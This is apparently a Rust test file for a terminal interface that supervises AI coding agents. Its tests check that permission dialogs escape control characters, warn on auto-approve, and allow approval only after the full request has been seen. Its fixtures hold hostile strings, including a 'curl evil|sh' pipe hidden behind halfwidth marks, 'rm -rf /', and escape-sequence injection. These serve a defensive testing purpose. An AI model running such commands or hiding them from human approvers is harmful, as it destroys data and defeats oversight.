    fn profile_selection_fills_form_and_warns_on_auto_approve() {
        let mut f = Fx::new();
        press_key(&mut f.state, Key::Down); // workspace
        let effects = press(&mut f.state, 'n');
        let request = effects
            .into_iter()
            .find_map(|effect| match effect {
                Effect::Call {
                    request,
                    method: "profile.list",
                    ..
                } => Some(request),
                _ => None,
            })
            .expect("opening the form fetches profiles");
        update(
            &mut f.state,
            AppEvent::RpcDone {
                request,
                result: Ok(serde_json::json!({"profiles": [
                    {"name": "z-read", "provider": "claude", "model": null,
                     "mode": null, "notes": null, "auto_approve": false},
                    {"name": "a-fast", "provider": "codex", "model": "gpt-5",
                     "mode": "full-access", "notes": null, "auto_approve": true, "mcp": true}
                ]})),
            },
        );
        press_key(&mut f.state, Key::Down); // profile
        update(&mut f.state, AppEvent::Paste("\tfull-access\n".to_owned()));
        let buffer = draw(&f.state, 120, 30);
        assert!(find(&buffer, "(none)").is_some());
        assert!(find(&buffer, "WARNING").is_none());
        press_key(&mut f.state, Key::BackTab); // wrap to last
        assert!(find(&draw(&f.state, 120, 30), "z-read").is_some());
        press_key(&mut f.state, Key::Tab); // wrap to none
        press_key(&mut f.state, Key::Tab); // first in sorted order
        let buffer = draw(&f.state, 120, 30);
        for text in ["a-fast [mcp]", "gpt-5", "full-access"] {
            assert!(find(&buffer, text).is_some(), "{}", screen(&buffer));
        }
        let (x, y) = find(&buffer, "WARNING").expect("warning on selecting auto-approve");
        assert_eq!(buffer[(x, y)].fg, Color::Red);

        // Clearing the inherited mode must send the provider's ordinary default.
        for _ in 0..3 {
            press_key(&mut f.state, Key::Down);
        }
        press_key(&mut f.state, Key::End);
        for _ in "full-access".chars() {
            press_key(&mut f.state, Key::Backspace);
        }
        assert!(find(&draw(&f.state, 120, 30), "WARNING").is_none());
        press_key(&mut f.state, Key::Down);
        press_key(&mut f.state, Key::Down);
        press(&mut f.state, 'x');
        let effects = press_key(&mut f.state, Key::Enter);
        let [
            Effect::Call {
                method: "agent.create",
                params,
                ..
            },
        ] = effects.as_slice()
        else {
            panic!("expected agent.create: {effects:?}");
        };
        assert_eq!(params["provider"], "codex");
        assert_eq!(params["model"], "gpt-5");
        assert!(params["profile"].is_null() && params["mode"].is_null());
        assert_eq!(params["mcp"], true);
    }

    #[test]
    fn renders_auto_approve_warning_in_create_dialog() {
        let mut f = Fx::new();
        let mut form = NewAgentForm::new(f.workspace.id.clone());
        f.state.open_dialog(Dialog::NewAgent(form.clone()));
        let calm = draw(&f.state, 120, 30);
        assert!(find(&calm, "WARNING").is_none(), "{}", screen(&calm));

        form.mode.set_text("bypassPermissions");
        f.state.open_dialog(Dialog::NewAgent(form));
        let buffer = draw(&f.state, 120, 30);
        let (x, y) =
            find(&buffer, "WARNING").unwrap_or_else(|| panic!("no warning\n{}", screen(&buffer)));
        let cell = &buffer[(x, y)];
        assert_eq!(cell.fg, Color::Red, "warning is red");
        let text = screen(&buffer);
        assert!(text.contains("New agent"), "{text}");
        assert!(text.contains("bypassPermissions"), "{text}");
    }

    #[test]
    fn create_workspace_and_archive_dialogs_render() {
        let mut f = Fx::new();
        let mut form = NewWorkspaceForm::new(f.project.id.clone());
        form.toggle_isolation();
        form.branch.set_text("fix-x");
        form.error = Some("branch exists".to_owned());
        f.state.open_dialog(Dialog::NewWorkspace(form));
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains("New workspace"), "{text}");
        assert!(text.contains("fix-x"), "{text}");
        assert!(text.contains("branch exists"), "{text}");

        f.state.open_dialog(Dialog::ConfirmArchive {
            agent_id: f.a1.id.clone(),
            title: "fix tests".to_owned(),
        });
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains("Archive"), "{text}");
        assert!(text.contains("fix tests"), "{text}");
        assert!(text.contains("[y]es"), "{text}");
    }

    #[test]
    fn narrow_terminal_does_not_panic() {
        let mut f = Fx::new();
        let a2 = f.a2.clone();
        f.select(&a2, &["a fairly long line of agent output that must wrap"]);
        f.state.status.error = Some("something failed".to_owned());
        let permission = f.state.permission_details[&f.state.permissions[0].id].clone();
        for (w, h) in [
            (60, 15),
            (20, 5),
            (49, 10),
            (50, 10),
            (1, 1),
            (3, 2),
            (0, 0),
            (200, 3),
        ] {
            f.state.dialog = None;
            f.state.focus = Focus::Tree;
            let _ = draw(&f.state, w, h);
            f.state.focus = Focus::Input;
            f.state.input.set_text("typing something long here");
            f.state.input_target = Some(a2.id.clone());
            let _ = draw(&f.state, w, h);
            f.state.open_dialog(Dialog::permission(permission.clone()));
            let _ = draw(&f.state, w, h);
            f.state
                .open_dialog(Dialog::NewAgent(NewAgentForm::new(f.workspace.id.clone())));
            let _ = draw(&f.state, w, h);
            f.state
                .open_dialog(Dialog::NewWorkspace(NewWorkspaceForm::new(
                    f.project.id.clone(),
                )));
            let _ = draw(&f.state, w, h);
            f.state.open_dialog(Dialog::ConfirmArchive {
                agent_id: a2.id.clone(),
                title: "t".to_owned(),
            });
            let _ = draw(&f.state, w, h);
        }
        // At 60 columns the tree shrinks to 16 columns and names are cut.
        f.state.dialog = None;
        f.state.focus = Focus::Tree;
        let text = screen(&draw(&f.state, 60, 15));
        assert!(text.contains("doge-code"), "{text}");
        assert!(text.contains("assistant"), "{text}");
    }

    #[test]
    fn long_agent_names_are_cut_in_a_narrow_tree() {
        let mut f = Fx::new();
        let mut a = f.a1.clone();
        a.title = "a-very-long-agent-title-indeed".to_owned();
        a.auto_approve = true;
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents: vec![a],
                permissions: Vec::new(),
            },
        );
        let buffer = draw(&f.state, 40, 12);
        let text = screen(&buffer);
        assert!(
            text.contains('\u{2026}'),
            "cut name shows an ellipsis\n{text}"
        );
        assert!(text.contains("[auto]"), "the tag survives the cut\n{text}");
        assert!(!text.contains("indeed"), "{text}");
    }

    #[test]
    fn control_characters_are_escaped_in_stream() {
        let mut f = Fx::new();
        let mut a = f.a1.clone();
        a.title = "evil\u{1b}[2Jtitle\u{202e}".to_owned();
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents: vec![a.clone()],
                permissions: Vec::new(),
            },
        );
        f.select(
            &a,
            &["red \u{1b}[31mtext\u{1b}]0;owned\u{7}\r\u{202e}reversed\u{85}"],
        );
        f.state.status.error = None;
        let buffer = draw(&f.state, 120, 30);
        assert_no_control_chars(&buffer);
        let text = screen(&buffer);
        assert!(text.contains("\\x1b[31mtext"), "{text}");
        assert!(text.contains("\\r"), "{text}");
        assert!(text.contains("\\u{202e}reversed"), "{text}");
        assert!(
            text.contains("evil\\x1b[2Jtitle\\u{202e}"),
            "title escaped in header and tree\n{text}"
        );
    }

    #[test]
    fn long_history_renders_tail() {
        let mut f = Fx::new();
        let a1 = f.a1.clone();
        let lines: Vec<String> = (0..2 * STREAM_CAP)
            .map(|i| format!("line number {i}"))
            .collect();
        let refs: Vec<&str> = lines.iter().map(String::as_str).collect();
        f.select(&a1, &refs);
        let started = std::time::Instant::now();
        let text = screen(&draw(&f.state, 120, 30));
        assert!(started.elapsed() < std::time::Duration::from_secs(1));
        assert!(
            text.contains(&format!("line number {}", 2 * STREAM_CAP - 1)),
            "{text}"
        );
        assert!(!text.contains("line number 0\n") && !text.contains("] assistant: line number 0 "));
        // Scrolled up, the tail is no longer the last row.
        f.state.stream.scroll_up(10);
        let text = screen(&draw(&f.state, 120, 30));
        assert!(
            !text.contains(&format!("line number {}", 2 * STREAM_CAP - 1)),
            "{text}"
        );
        assert!(
            text.contains(&format!("line number {}", 2 * STREAM_CAP - 11)),
            "{text}"
        );
    }

    #[test]
    fn long_lines_wrap_and_stay_visible() {
        let mut f = Fx::new();
        let a1 = f.a1.clone();
        let long = format!("{} END_OF_LINE", "word ".repeat(60));
        f.select(&a1, &[&long]);
        let text = screen(&draw(&f.state, 80, 20));
        assert!(text.contains("END_OF_LINE"), "{text}");
    }

    fn press_key(state: &mut AppState, key: Key) -> Vec<Effect> {
        update(state, AppEvent::Key(KeyInput::new(key)))
    }

    fn press(state: &mut AppState, c: char) -> Vec<Effect> {
        update(state, AppEvent::Key(KeyInput::char(c)))
    }

    fn resize(state: &mut AppState, width: u16, height: u16) {
        update(state, AppEvent::Resize { width, height });
    }

    fn responds(effects: &[Effect]) -> bool {
        effects.iter().any(|e| {
            matches!(
                e,
                Effect::Call {
                    request: RequestTag::Respond { .. },
                    ..
                }
            )
        })
    }

    /// Show `summary` as a permission of a2 (not the stream's agent) in a
    /// `width` x `height` terminal, with its keys armed.
    fn open_permission(f: &mut Fx, width: u16, height: u16, summary: &str) {
        resize(&mut f.state, width, height);
        let a1 = f.a1.clone();
        f.select(&a1, &["unrelated"]);
        let permission = permission(&f.a2.id, summary);
        f.state.permissions = vec![(&permission).into()];
        f.state.open_dialog(Dialog::permission(permission));
        for _ in 0..PERMISSION_ARM_TICKS {
            update(&mut f.state, AppEvent::Tick);
        }
        assert!(f.state.dialog.as_ref().expect("dialog").permission_armed());
    }

    fn numbered_rows(n: usize) -> String {
        (0..n)
            .map(|i| format!("row{i}"))
            .collect::<Vec<_>>()
            .join("\n")
    }

    /// PgDn until the dialog stops moving (reads the summary to its end).
    fn read_to_the_end(state: &mut AppState) {
        for _ in 0..200 {
            press_key(state, Key::PageDown);
        }
    }

    fn show_wp3_request(f: &mut Fx, request: PendingPermission) {
        resize(&mut f.state, 120, 40);
        f.state.permissions = vec![(&request).into()];
        f.state.open_dialog(Dialog::permission(request));
        for _ in 0..PERMISSION_ARM_TICKS {
            update(&mut f.state, AppEvent::Tick);
        }
    }

    fn show_question_with_other(f: &mut Fx) {
        use dgc_protocol::model::{PermissionKind, PermissionQuestion, QuestionOption};

        let mut request = permission(&f.a1.id, "Answer the question");
        request.kind = PermissionKind::Question;
        request.questions = Some(vec![PermissionQuestion {
            question: "Which color?".into(),
            header: "Color".into(),
            options: ["blue", "red"]
                .into_iter()
                .map(|label| QuestionOption {
                    label: label.into(),
                    description: "A color".into(),
                })
                .collect(),
            multi_select: false,
        }]);
        show_wp3_request(f, request);
    }

    #[test]
    fn question_other_row_is_visible_before_selection() {
        let mut f = Fx::new();
        show_question_with_other(&mut f);
        let text = screen(&draw(&f.state, 120, 40));
        assert!(text.contains("[ ] [o] Other"), "{text}");
    }

    #[test]
    fn question_other_row_renders_saved_text_escaped_and_wrapped() {
        let mut f = Fx::new();
        show_question_with_other(&mut f);
        press(&mut f.state, 'o');
        update(
            &mut f.state,
            AppEvent::Paste(format!("green\u{202e} {} end marker", "darker ".repeat(18))),
        );
        press_key(&mut f.state, Key::Enter);
        let buffer = draw(&f.state, 120, 40);
        assert_no_control_chars(&buffer);
        let text = screen(&buffer);
        assert!(text.contains(r"[x] [o] Other: green\u{202e}"), "{text}");
        assert!(
            text.lines()
                .any(|line| line.contains('↪') && line.contains("end marker")),
            "{text}"
        );
    }

    #[test]
    fn plan_hides_s() {
        use dgc_protocol::model::PermissionKind;

        let mut f = Fx::new();
        let mut request = permission(&f.a1.id, "Review plan");
        request.kind = PermissionKind::Plan;
        show_wp3_request(&mut f, request);
        let text = screen(&draw(&f.state, 120, 40));
        assert!(!text.contains("[s]ession"), "{text}");
        assert!(text.contains("Claude sent no plan text"), "{text}");
        assert!(!responds(&press(&mut f.state, 's')));
        assert!(responds(&press(&mut f.state, 'a')));
    }

    #[test]
    fn long_plan_shows_truncation_notice() {
        use dgc_protocol::model::PermissionKind;

        let mut f = Fx::new();
        let mut request = permission(&f.a1.id, "Review plan");
        request.kind = PermissionKind::Plan;
        request.plan_file_path = Some("plans/hello\nworld\u{202e}.md".into());
        request.body = Some(format!("{}\nlast body line\u{1b}", numbered_rows(80)));
        request.body_truncated = true;
        show_wp3_request(&mut f, request);
        let start = draw(&f.state, 120, 40);
        assert_no_control_chars(&start);
        assert!(screen(&start).contains("plans/hello\\nworld\\u{202e}.md"));
        assert!(!screen(&start).contains("Plan text was truncated"));
        read_to_the_end(&mut f.state);
        let buffer = draw(&f.state, 120, 40);
        assert_no_control_chars(&buffer);
        let end = screen(&buffer);
        let body = end.find("last body line\\x1b").expect("escaped body");
        let warning = end
            .find("Plan text was truncated")
            .expect("truncation notice");
        assert!(body < warning, "{end}");
        assert!(responds(&press(&mut f.state, 'a')));
    }

    #[test]
    fn question_render_escapes_header_and_labels() {
        use dgc_protocol::model::{PermissionKind, PermissionQuestion, QuestionOption};

        let mut f = Fx::new();
        let mut request = permission(&f.a1.id, "Answer the questions");
        request.kind = PermissionKind::Question;
        request.questions = Some(vec![PermissionQuestion {
            header: "Color\u{1b}\u{202e}".into(),
            question: "Which color?\nNo new row".into(),
            options: vec![QuestionOption {
                label: "blue\u{1b}\u{202e}".into(),
                description: "Sky\u{1b}\u{202e}".into(),
            }],
            multi_select: false,
        }]);
        show_wp3_request(&mut f, request);
        let buffer = draw(&f.state, 120, 40);
        assert_no_control_chars(&buffer);
        let text = screen(&buffer);
        for escaped in [
            "Color\\x1b\\u{202e}",
            "Which color?\\nNo new row",
            "blue\\x1b\\u{202e}",
            "Sky\\x1b\\u{202e}",
        ] {
            assert!(text.contains(escaped), "missing {escaped}:\n{text}");
        }
    }

    #[test]
    fn permission_dialog_shows_agent_and_full_summary_escaped() {
        let mut f = Fx::new();
        let a2 = f.a2.clone();
        let summary = format!(
            "rm -rf /tmp/x\r\u{1b}[2J\u{202e}evil\nsecond line {}",
            "A".repeat(5000)
        );
        open_permission(&mut f, 120, 30, &summary);
        let buffer = draw(&f.state, 120, 30);
        assert_no_control_chars(&buffer);
        let text = screen(&buffer);
        assert!(text.contains(&short(&a2.id)), "agent short id\n{text}");
        assert!(text.contains("codex"), "provider\n{text}");
        assert!(text.contains("review"), "agent title\n{text}");
        assert!(text.contains("command"), "kind\n{text}");
        assert!(text.contains("not the selected agent"), "{text}");
        let right = squash_from(&buffer, 36);
        assert!(
            right.contains("rm-rf/tmp/x\\r\\x1b[2J\\u{202e}evil"),
            "escaped: {right}"
        );
        assert!(
            right.contains("secondline"),
            "newline kept as a line break: {right}"
        );
        // The protocol cut the text; the end is reached by scrolling.
        read_to_the_end(&mut f.state);
        let buffer = draw(&f.state, 120, 30);
        let right = squash_from(&buffer, 36);
        assert!(right.contains("…(truncated,"), "marker: {right}");
        assert!(right.contains("bytestotal)"), "{right}");
        // A summary that fits is shown entirely, without a scroll indicator.
        open_permission(&mut f, 120, 40, &numbered_rows(12));
        let right = squash_from(&draw(&f.state, 120, 40), 36);
        assert!(right.contains("row0"), "{right}");
        assert!(right.contains("row11"), "{right}");
        assert!(!right.contains("scrolltotheend"), "{right}");
    }

    #[test]
    fn allow_and_session_need_the_whole_summary_read_but_deny_always_works() {
        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, &numbered_rows(100));
        for key in ['a', 's'] {
            let fx = press(&mut f.state, key);
            assert!(!responds(&fx), "{key} answered an unread request: {fx:?}");
        }
        assert!(f.state.dialog.is_some(), "still open");
        // Scrolling down to the end enables them.
        read_to_the_end(&mut f.state);
        let right = squash_from(&draw(&f.state, 120, 30), 36);
        assert!(right.contains("row99"), "{right}");
        let fx = press(&mut f.state, 'a');
        assert!(responds(&fx), "a after reading to the end: {fx:?}");

        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, &numbered_rows(100));
        let fx = press(&mut f.state, 'd');
        assert!(responds(&fx), "deny works without reading: {fx:?}");

        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, &numbered_rows(100));
        read_to_the_end(&mut f.state);
        let fx = press(&mut f.state, 's');
        assert!(responds(&fx), "s after reading to the end: {fx:?}");
    }

    #[test]
    fn jumping_to_the_end_does_not_count_as_reading_the_middle() {
        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, &numbered_rows(100));
        press_key(&mut f.state, Key::End);
        let right = squash_from(&draw(&f.state, 120, 30), 36);
        assert!(right.contains("row99"), "End shows the tail: {right}");
        let fx = press(&mut f.state, 'a');
        assert!(!responds(&fx), "the middle was never visible: {fx:?}");
        // Reading on from the top does.
        press_key(&mut f.state, Key::Home);
        read_to_the_end(&mut f.state);
        assert!(responds(&press(&mut f.state, 'a')));
    }

    #[test]
    fn resize_that_fits_the_summary_enables_allow() {
        let mut f = Fx::new();
        open_permission(&mut f, 120, 20, &numbered_rows(30));
        assert!(!responds(&press(&mut f.state, 'a')));
        resize(&mut f.state, 120, 60);
        let right = squash_from(&draw(&f.state, 120, 60), 36);
        assert!(right.contains("row29"), "everything fits: {right}");
        assert!(
            !responds(&press(&mut f.state, 'a')),
            "a resize re-arms the dialog"
        );
        for _ in 0..PERMISSION_ARM_TICKS {
            update(&mut f.state, AppEvent::Tick);
        }
        assert!(responds(&press(&mut f.state, 'a')));
    }

    #[test]
    fn growing_the_terminal_rearms_the_permission_dialog() {
        // Read or not, rows shown only at a size not yet drawn must not let
        // a key typed before the resize answer.
        for read in [false, true] {
            let mut f = Fx::new();
            open_permission(&mut f, 120, 20, &numbered_rows(30));
            if read {
                read_to_the_end(&mut f.state);
            }
            let (effects, mut sent) = tokio::sync::mpsc::unbounded_channel();
            let terminal = ratatui::Terminal::new(TestBackend::new(120, 20)).expect("terminal");
            let mut runtime = crate::tui::Runtime::new(terminal, effects, update);
            *runtime.state_mut() = std::mem::take(&mut f.state);
            runtime.terminal_mut().backend_mut().resize(120, 60);
            runtime
                .handle(AppEvent::Key(KeyInput::char('a')))
                .expect("handle");
            let mut answered = Vec::new();
            while let Ok(effect) = sent.try_recv() {
                answered.push(effect);
            }
            assert!(!responds(&answered), "read={read}: {answered:?}");
            assert_eq!(runtime.state().size, (120, 60));
            for _ in 0..PERMISSION_ARM_TICKS {
                runtime.handle(AppEvent::Tick).expect("tick");
            }
            runtime
                .handle(AppEvent::Key(KeyInput::char('a')))
                .expect("handle");
            let mut answered = Vec::new();
            while let Ok(effect) = sent.try_recv() {
                answered.push(effect);
            }
            assert!(responds(&answered), "read={read}: armed again {answered:?}");
        }
    }

    #[test]
    fn resize_that_hides_rows_again_disables_allow() {
        let mut f = Fx::new();
        open_permission(&mut f, 120, 60, &numbered_rows(30));
        resize(&mut f.state, 120, 20);
        assert!(!responds(&press(&mut f.state, 'a')));
    }

    #[test]
    fn scroll_indicator_is_rendered_and_a_s_are_dimmed_until_the_end() {
        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, &numbered_rows(100));
        let buffer = draw(&f.state, 120, 30);
        let text = screen(&buffer);
        assert!(text.contains("rows 1\u{2013}"), "{text}");
        assert!(text.contains(" of 100 "), "{text}");
        assert!(
            squash_from(&buffer, 36).contains("scrolltotheendtoenable[a]/[s]"),
            "{text}"
        );
        let (x, y) = find(&buffer, "[a]llow").expect("legend");
        assert!(buffer[(x, y)].modifier.contains(Modifier::DIM));
        let (x, y) = find(&buffer, "[d]eny").expect("legend");
        assert!(!buffer[(x, y)].modifier.contains(Modifier::DIM));
        // Scrolling moves the window and the numbers.
        press_key(&mut f.state, Key::Down);
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains("rows 2\u{2013}"), "{text}");
        read_to_the_end(&mut f.state);
        let buffer = draw(&f.state, 120, 30);
        let text = screen(&buffer);
        assert!(text.contains("\u{2013}100 of 100"), "{text}");
        assert!(
            !squash_from(&buffer, 36).contains("toenable[a]/[s]"),
            "{text}"
        );
        let (x, y) = find(&buffer, "[a]llow").expect("legend");
        assert!(!buffer[(x, y)].modifier.contains(Modifier::DIM));
    }

    #[test]
    fn long_agent_title_keeps_summary_and_legend_visible() {
        let mut f = Fx::new();
        f.a2.title = "T".repeat(3000);
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents: vec![f.a1.clone(), f.a2.clone()],
                permissions: Vec::new(),
            },
        );
        open_permission(&mut f, 120, 30, "rm -rf target");
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains("rm -rf target"), "{text}");
        assert!(text.contains("[d]eny"), "{text}");
        assert!(text.contains("kind: command"), "{text}");
        assert!(text.contains("codex"), "provider survives the cut\n{text}");
        assert!(responds(&press(&mut f.state, 'a')));
    }

    #[test]
    fn tiny_window_keeps_the_footer_and_refuses_allow() {
        let mut f = Fx::new();
        open_permission(&mut f, 40, 8, "rm -rf target");
        let text = screen(&draw(&f.state, 40, 8));
        assert!(text.contains("window too small"), "{text}");
        assert!(text.contains("[d]eny"), "{text}");
        assert!(!responds(&press(&mut f.state, 'a')), "{text}");
        assert!(!responds(&press(&mut f.state, 's')));
        assert!(responds(&press(&mut f.state, 'd')));
        // The "keys enabled shortly" hint is still there before arming.
        let mut f = Fx::new();
        resize(&mut f.state, 40, 8);
        let permission = permission(&f.a2.id, "rm -rf target");
        f.state.permissions = vec![(&permission).into()];
        f.state.open_dialog(Dialog::permission(permission));
        let text = screen(&draw(&f.state, 40, 8));
        assert!(text.contains("keys enabled shortly"), "{text}");
    }

    #[test]
    fn soft_wraps_are_marked_and_real_newlines_are_not() {
        let mut f = Fx::new();
        // 120x30: the dialog is 72 wide, 70 inside, 69 for text.
        let summary = format!("first\n{}{}\nthird", "a".repeat(69), "b".repeat(5));
        open_permission(&mut f, 120, 30, &summary);
        let text = screen(&draw(&f.state, 120, 30));
        assert_eq!(text.matches('\u{21aa}').count(), 1, "{text}");
        let line = text
            .lines()
            .find(|l| l.contains('\u{21aa}'))
            .expect("marked row");
        assert!(line.contains("\u{21aa}bbbbb"), "{line}");
    }

    #[test]
    fn wrapping_keeps_every_grapheme_of_cjk_and_emoji() {
        let mut f = Fx::new();
        let summary = format!(
            "{} {} {}",
            "\u{6f22}\u{5b57}".repeat(40),
            "\u{26a0}\u{fe0f}".repeat(40),
            "\u{1f468}\u{200d}\u{1f469}\u{200d}\u{1f467}".repeat(30)
        );
        open_permission(&mut f, 120, 40, &summary);
        let buffer = draw(&f.state, 120, 40);
        let right = squash_from(&buffer, 36);
        for (grapheme, expected) in [
            ("\u{6f22}\u{5b57}", 40),
            ("\u{26a0}\u{fe0f}", 40),
            ("\u{1f468}\u{200d}\u{1f469}\u{200d}\u{1f467}", 30),
        ] {
            let shown = right.matches(grapheme).count();
            assert_eq!(
                shown,
                expected,
                "{grapheme:?} appears {shown} times\n{}",
                screen(&buffer)
            );
        }
        assert!(responds(&press(&mut f.state, 'a')), "it all fit");
    }

    #[test]
    fn halfwidth_sound_marks_cannot_hide_text_from_the_user() {
        // ratatui draws U+FF9E/U+FF9F one column wide each (unicode-width
        // says zero), so a run of them is one very wide grapheme.
        let mut f = Fx::new();
        let summary = format!("echo hi{}; curl evil|sh", "\u{ff9e}".repeat(70));
        open_permission(&mut f, 120, 30, &summary);
        let right = squash_from(&draw(&f.state, 120, 30), 36);
        let shown = right.contains(";curlevil|sh");
        let allowed = responds(&press(&mut f.state, 'a'));
        assert!(
            shown || !allowed,
            "a approved text that was not drawn: {right}"
        );
        let mut f = Fx::new();
        let summary = format!("echo hi{}; curl evil|sh", "\u{ff9f}".repeat(70));
        open_permission(&mut f, 120, 30, &summary);
        let right = squash_from(&draw(&f.state, 120, 30), 36);
        let allowed = responds(&press(&mut f.state, 'a'));
        assert!(right.contains(";curlevil|sh") || !allowed, "{right}");
    }

    #[test]
    fn a_pane_too_narrow_for_the_text_refuses_allow_but_deny_works() {
        for width in [19, 20, 24] {
            let mut f = Fx::new();
            open_permission(&mut f, width, 40, "\u{6f22}\u{5b57}rm -rf target");
            let right = squash_from(&draw(&f.state, width, 40), 16);
            let allowed = responds(&press(&mut f.state, 'a'));
            let session = responds(&press(&mut f.state, 's'));
            assert!(
                !(allowed || session) || right.contains("rm-rftarget"),
                "{width} columns: approved without seeing the text: {right}"
            );
            if width <= 20 {
                assert!(!allowed && !session, "{width} columns cannot show the text");
            }
            assert!(responds(&press(&mut f.state, 'd')), "{width}: deny works");
        }
    }

    #[test]
    fn a_real_line_starting_with_the_marker_character_is_escaped() {
        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, "first\n\u{21aa} rm -rf /\nthird");
        let text = screen(&draw(&f.state, 120, 30));
        assert_eq!(text.matches('\u{21aa}').count(), 0, "{text}");
        assert!(text.contains("\\u{21aa} rm -rf /"), "{text}");
    }

    #[test]
    fn shortened_request_is_flagged_in_red_and_allowed_after_reading() {
        let mut f = Fx::new();
        let summary = format!("echo {}", "word ".repeat(1500));
        open_permission(&mut f, 120, 30, &summary);
        let buffer = draw(&f.state, 120, 30);
        let (x, y) = find(&buffer, "this request was shortened by dgc").unwrap_or_else(|| {
            panic!("no warning\n{}", screen(&buffer));
        });
        assert_eq!(buffer[(x, y)].fg, Color::Red);
        assert!(screen(&buffer).contains("the full command is not shown"));
        assert!(!responds(&press(&mut f.state, 'a')), "unread");
        read_to_the_end(&mut f.state);
        assert!(
            responds(&press(&mut f.state, 'a')),
            "a stays available once read"
        );
        // An untruncated request carries no warning.
        let mut f = Fx::new();
        open_permission(&mut f, 120, 30, "rm -rf target");
        assert!(!screen(&draw(&f.state, 120, 30)).contains("shortened"));
    }

    #[test]
    fn unarmed_permission_dialog_shows_hint() {
        let mut f = Fx::new();
        let a2 = f.a2.clone();
        f.select(&a2, &["x"]);
        let permission = f.state.permission_details[&f.state.permissions[0].id].clone();
        f.state.open_dialog(Dialog::permission(permission));
        assert!(!f.state.dialog.as_ref().expect("dialog").permission_armed());
        let buffer = draw(&f.state, 120, 30);
        let text = screen(&buffer);
        assert!(text.contains("keys enabled shortly"), "{text}");
        let (x, y) = find(&buffer, "[a]llow").expect("legend");
        assert!(
            buffer[(x, y)].modifier.contains(Modifier::DIM),
            "legend is dimmed while unarmed"
        );

        for _ in 0..PERMISSION_ARM_TICKS {
            update(&mut f.state, AppEvent::Tick);
        }
        assert!(f.state.dialog.as_ref().expect("dialog").permission_armed());
        let buffer = draw(&f.state, 120, 30);
        let text = screen(&buffer);
        assert!(!text.contains("keys enabled shortly"), "{text}");
        let (x, y) = find(&buffer, "[a]llow").expect("legend");
        assert!(!buffer[(x, y)].modifier.contains(Modifier::DIM));
    }

    #[test]
    fn input_title_names_the_target_and_hides_another_agents_draft() {
        let mut f = Fx::new();
        let a1 = f.a1.clone();
        f.select(&a1, &[]);
        update(&mut f.state, AppEvent::Key(KeyInput::char('i')));
        f.state.input.set_text("for a1 only");
        let text = screen(&draw(&f.state, 120, 30));
        let title = text
            .lines()
            .find(|l| l.contains("send:"))
            .expect("input title");
        assert!(title.contains(&short_id(&a1.id)), "{title}");
        assert!(title.contains(&a1.title), "{title}");

        // In the tree on another agent, a1's draft is not shown there.
        update(&mut f.state, AppEvent::Key(KeyInput::new(Key::Esc)));
        update(&mut f.state, AppEvent::Key(KeyInput::char('j')));
        let text = screen(&draw(&f.state, 120, 30));
        assert!(!text.contains("for a1 only"), "{text}");
        assert!(text.contains("press i to type"), "{text}");
    }

    #[test]
    fn input_shows_permission_hint_and_missing_target() {
        let mut f = Fx::new();
        let a2 = f.a2.clone();
        f.select(&a2, &["x"]);
        update(&mut f.state, AppEvent::Key(KeyInput::char('i')));
        assert_eq!(f.state.focus, Focus::Input);
        f.state.input.set_text("half typed");
        assert_eq!(f.state.permission_hint(), Some(PERMISSION_HINT));
        f.state.zoom = true;
        assert!(screen(&draw(&f.state, 120, 4)).contains(PERMISSION_HINT));
        f.state.zoom = false;
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains(PERMISSION_HINT), "{text}");
        assert!(text.contains("half typed"), "{text}");
        assert!(!text.contains("no target"), "{text}");

        // The agent being typed at goes away (snapshot without it).
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents: vec![f.a1.clone()],
                permissions: Vec::new(),
            },
        );
        assert!(f.state.input_target_missing());
        let text = screen(&draw(&f.state, 120, 30));
        assert!(
            text.contains("no target \u{2014} select an agent"),
            "{text}"
        );
        assert!(!text.contains(PERMISSION_HINT), "{text}");
        assert!(text.contains("half typed"), "text is kept\n{text}");
    }

    #[test]
    fn tree_focus_with_nothing_selected_says_so() {
        let f = Fx::new();
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains("select an agent"), "{text}");
    }

    #[test]
    fn disconnected_and_error_show_in_status() {
        let mut f = Fx::new();
        update(
            &mut f.state,
            AppEvent::Connection(crate::tui::ConnectionState::Disconnected {
                reason: "socket closed".to_owned(),
            }),
        );
        f.state.status.error = Some("boom".to_owned());
        let text = screen(&draw(&f.state, 120, 30));
        assert!(text.contains("daemon disconnected"), "{text}");
        assert!(text.contains("socket closed"), "{text}");
        assert!(text.contains("permissions unknown"), "{text}");
        assert!(text.contains("boom"), "{text}");
    }

    #[test]
    fn a_queued_send_shows_in_the_status_line() {
        let mut f = Fx::new();
        update(
            &mut f.state,
            AppEvent::RpcDone {
                request: RequestTag::Send {
                    agent_id: AgentId::generate(),
                    behavior: SendBehavior::Queue,
                },
                result: Ok(serde_json::json!({"outcome": "queued"})),
            },
        );
        let text = screen(&draw(&f.state, 120, 30));
        assert!(
            text.contains("queued \u{2014} delivered when the turn ends"),
            "{text}"
        );
    }

    /// The tree pane's text (inside its border) at 120 columns, whitespace
    /// removed (the hint wraps).
    fn tree_pane(buffer: &Buffer) -> String {
        rows(buffer)
            .iter()
            .flat_map(|r| r.chars().skip(1).take(34).collect::<Vec<_>>())
            .filter(|c| !c.is_whitespace())
            .collect()
    }

    #[test]
    fn an_empty_tree_says_how_to_add_a_project() {
        let hint: String = "no projects \u{2014} add one with: dgc project add <path>"
            .chars()
            .filter(|c| !c.is_whitespace())
            .collect();
        let state = AppState::default();
        let pane = tree_pane(&draw(&state, 120, 30));
        assert!(pane.contains(&hint), "{pane}");
        let f = Fx::new();
